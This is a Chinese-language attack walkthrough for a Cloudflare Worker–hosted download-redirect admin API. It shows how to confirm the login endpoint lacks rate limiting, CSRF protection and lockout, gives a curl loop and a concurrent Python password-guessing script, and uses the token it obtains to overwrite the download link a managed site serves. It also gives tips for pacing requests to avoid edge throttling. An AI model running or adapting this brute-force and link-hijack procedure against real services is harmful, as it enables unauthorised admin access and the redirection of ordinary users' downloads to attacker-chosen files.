# 背景

目标为「下载重定向引擎」型自建服务：多个站点共用同一套管理 API，前端只有登录页 + 链接编辑页，全部托管在 Cloudflare Worker（`/cdn-cgi/trace` 的 `h=` 即自身域名，任意未定义 GET 路径 200 且只回 53B 兜底页，无 Origin 源站）。

# 前置条件

- 目标公网可达（经 Cloudflare 即可，无需源站 IP）。
- 请求体必须是 `Content-Type: application/json`；不是 form。
- 不需要任何 Cookie / CSRF token / 验证码；接口也不设失败锁定。

# 步骤 0：确认接口是口令 oracle

```http
POST /api/login HTTP/2
Host: <TARGET>
Content-Type: application/json

{}
```

```http
HTTP/2 401
content-type: application/json

{"success":false,"error":"密码错误"}
```

判据：空口令也稳定回同一句 `密码错误`（不是参数缺失错误、不是 429、不 Set-Cookie）→ 该接口只校验口令、无任何前置防线，可无限制试。

# 步骤 1：无限速率验证口令强度

```bash
# 低噪声基线
for p in admin123 123456 12345678 <站点名>@2026 <站点名>2026 '<域名前缀>'@2026; do
  curl -s -o /tmp/r.json -w '%{http_code} ' -X POST "https://<TARGET>/api/login" \
    -H 'Content-Type: application/json' --data "{\"username\":\"admin\",\"password\":\"$p\"}"
  cat /tmp/r.json; echo " <- $p"
  sleep 1
done
```

```python
# 并发版要点（实测 6 并发 2964 次零 429/5xx）
import concurrent.futures, json, urllib.request
def try_pw(pw):
    req = urllib.request.Request("https://<TARGET>/api/login",
        data=json.dumps({"username": "admin", "password": pw}).encode(),
        headers={"Content-Type": "application/json"}, method="POST")
    try:
        with urllib.request.urlopen(req) as r:
            return pw, r.status, json.loads(r.read())
    except urllib.error.HTTPError as e:
        return pw, e.code, json.loads(e.read())
```

判定成功：HTTP 200 + `{"success":true,"token":"..."}`。401 全程文案一致，不可用于账号枚举（用户名不参与校验）。

# 步骤 2：用 token 做实锤写操作

```http
POST /api/save-link HTTP/2
Host: <TARGET>
Authorization: Bearer <login 返回的 token>
Content-Type: application/json

{"site":"<被管理站点域名>","link":"https://example.com"}
```

无 token 基线为 401 `{"error":"非预期或登录已过期"}`；携带有效 token 返回成功即证明写权限同源，站点分发链接可被任意改写。

# 失败常见原因

- 漏 `Content-Type: application/json` → 落到空口令分支，全部 401，误判「无此漏洞」。
- 把不同 401 文案当作账号 oracle 去做用户名枚举 → 本类接口通常只有固定一个管理员，别浪费请求。
- 并发直接上几十 → CF 边缘偶发限速，先 1/s 探边界再升并发。
- 用浏览器表单编码提交 → 400/401 混合，判据不可读。